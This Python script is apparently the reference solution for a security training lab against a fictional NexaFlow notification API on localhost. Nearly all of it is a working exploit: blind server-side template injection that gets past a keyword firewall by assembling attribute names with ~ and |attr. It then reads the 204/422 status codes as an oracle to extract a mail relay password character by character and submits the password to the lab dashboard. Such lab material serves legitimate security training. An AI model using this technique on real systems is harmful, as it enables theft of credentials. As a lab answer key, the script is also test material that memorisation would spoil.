#!/usr/bin/env python3
"""REST-VH-02 Notification dry-run: a status code is the only answer. Reference solution.

    python3 solution.py --app http://127.0.0.1:8580 --academy http://127.0.0.1:8590

The v3 dry run takes only a JSON merge patch and answers 204 (the message would be sent) or 422 (it would not,
or it could not be rendered), with no body. The script gets past the API firewall (no "password", "relay", "["
or "__") by building the attribute names with ~ and |attr, extracts the 8-character mail relay password with a
binary search (about 6 dry runs a character, well under the 120 a minute limit) and submits it on the lab page.
Python 3 standard library only. Exit status 0: the dashboard accepted the password; 1: a step was blocked (the
patched build stops at step 3).
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB_ID = "api-rest-vh-status-oracle"
DRY_RUN = "/api/v3/notifications/dry-run"
MERGE_PATCH = "application/merge-patch+json"
ALPHABET = "0123456789abcdefghijklmnopqrstuvwxyz"       # sorted: digits before letters
LENGTH = 8
# tenant.mail_relay.password without the words, the brackets or the underscores the firewall refuses
PASSWORD = "(tenant|attr('mail_re'~'lay')|attr('pass'~'word'))"


class Blocked(Exception):
    """A step did not work: the patched build stops the chain here."""


class Response:
    def __init__(self, status: int, headers, text: str):
        self.status, self.headers, self.text = status, headers, text

    def json(self):
        return json.loads(self.text) if self.text else None


class Browser:
    """A cookie-keeping browser session for HTML forms with a CSRF token."""

    def __init__(self, base: str):
        self.base = base.rstrip("/")
        self.opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

    def page(self, path: str) -> str:
        with self.opener.open(self.base + path, timeout=60) as resp:
            return resp.read().decode()

    def post_form(self, path: str, fields: dict, csrf_from: str | None = None) -> tuple[int, str]:
        token = re.search(r'name="csrf_token" value="([^"]+)"', self.page(csrf_from or path)).group(1)
        data = urllib.parse.urlencode({**fields, "csrf_token": html.unescape(token)}).encode()
        try:
            with self.opener.open(self.base + path, data, timeout=60) as resp:
                return resp.status, resp.read().decode()
        except urllib.error.HTTPError as err:
            return err.code, err.read().decode()


class NexaFlow(Browser):
    """NexaFlow through the gateway: a signed-in browser session for pages, the account's API key for the API."""

    def __init__(self, app: str, user: str, password: str):
        super().__init__(app)
        self.post_form("/login", {"username": user, "password": password})
        match = re.search(r"nfk_[0-9a-f]{32}", self.page("/account"))
        if not match:
            raise Blocked(f"could not sign in to NexaFlow as {user}")
        self.key = match.group(0)

    def api(self, method: str, path: str, body=None, headers: dict | None = None,
            content_type: str = "application/json") -> Response:
        hdrs = {"X-API-Key": self.key, **(headers or {})}
        data = None
        if body is not None:
            data = body.encode() if isinstance(body, str) else json.dumps(body).encode()
            hdrs["Content-Type"] = content_type
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=hdrs)
        try:
            with urllib.request.urlopen(req, timeout=60) as resp:
                return Response(resp.status, resp.headers, resp.read().decode())
        except urllib.error.HTTPError as err:
            return Response(err.code, err.headers, err.read().decode())


def dry_run(nf: NexaFlow, body: str, content_type: str = MERGE_PATCH) -> Response:
    """One dry run of notification template 1 with a patched body; waits out the rate limit if it is reached."""
    while True:
        r = nf.api("POST", DRY_RUN, {"body": body}, content_type=content_type)
        if r.status != 429:
            return r
        time.sleep(int(r.headers.get("Retry-After") or 5))


def deliverable(nf: NexaFlow, condition: str) -> bool:
    r = dry_run(nf, "{%% if %s %%}x{%% endif %%}" % condition)
    if r.status not in (204, 422):
        raise Blocked(f"unexpected answer {r.status}: {r.text[:200]}")
    return r.status == 204


def extract(nf: NexaFlow) -> tuple[str, int]:
    """Binary search, one character at a time: password >= prefix + c holds exactly when the next character is c
    or later, so the largest such c is the next character."""
    found, checks = "", 0
    for _ in range(LENGTH):
        low, high = 0, len(ALPHABET) - 1
        while low < high:
            mid = (low + high + 1) // 2
            checks += 1
            if deliverable(nf, f"{PASSWORD} >= '{found + ALPHABET[mid]}'"):
                low = mid
            else:
                high = mid - 1
        found += ALPHABET[low]
        print(f"    {found}")
    return found, checks


def submit(academy: str, secret: str) -> bool:
    """Submit the password on the lab page, the way the dashboard's form does, and read the lab's status."""
    dashboard = Browser(academy)
    try:
        dashboard.post_form(f"/labs/{LAB_ID}/submit", {"secret": secret}, csrf_from=f"/labs/{LAB_ID}")
        for _ in range(20):
            status = json.loads(dashboard.page(f"/api/labs/{LAB_ID}/status"))
            if status.get("solved"):
                return True
            time.sleep(0.5)
    except (urllib.error.URLError, ValueError, AttributeError) as exc:
        raise Blocked(f"step 5: the dashboard at {academy} did not take the answer ({exc})") from None
    return False


def solve(args) -> str:
    nf = NexaFlow(args.app, args.user, args.password)
    print(f"[0] signed in as {args.user}; API key {nf.key[:8]}…")

    # 1. A dry run is a merge patch of a saved notification; anything else is 415.
    plain = dry_run(nf, "Hello", content_type="application/json")
    saved = nf.api("POST", DRY_RUN, {}, content_type=MERGE_PATCH)
    print(f"[1] application/json: {plain.status}; merge patch of nothing (the saved message): {saved.status}")

    # 2. The firewall reads every decoded value.
    direct = dry_run(nf, "{{ tenant.mail_relay.password }}")
    print(f"[2] direct reference: {direct.status} {direct.headers.get('X-Firewall-Rule')}")

    # 3. A condition is the oracle: 204 when it holds, 422 when it does not.
    if not (deliverable(nf, "7*7 == 49") and not deliverable(nf, "7*7 == 50")):
        raise Blocked("step 3: conditions do not change the answer")
    if not deliverable(nf, f"{PASSWORD} is string"):
        raise Blocked("step 3: the template context holds no relay password (every check answers 422)")
    print(f"[3] {PASSWORD} is a string: 204")

    # 4. Extract it.
    secret, checks = extract(nf)
    if not deliverable(nf, f"{PASSWORD} == '{secret}'"):
        raise Blocked(f"step 4: the extracted value {secret} does not match")
    print(f"[4] relay password {secret} ({checks} dry runs, confirmed with ==)")

    # 5. Submit it on the dashboard.
    if not submit(args.academy, secret):
        raise Blocked("step 5: the dashboard did not accept the password")
    print("[5] submitted on the lab page: accepted, lab solved")
    return secret


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--app", default="http://127.0.0.1:8580", help="NexaFlow base URL")
    parser.add_argument("--academy", default="http://127.0.0.1:8590", help="training dashboard base URL")
    parser.add_argument("--user", default="priya.raman")
    parser.add_argument("--password", default="NexaFlow!2026")
    args = parser.parse_args()
    try:
        secret = solve(args)
    except Blocked as exc:
        print(f"BLOCKED at {exc}")
        return 1
    print(f"OBJECTIVE: the mail relay password is {secret}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
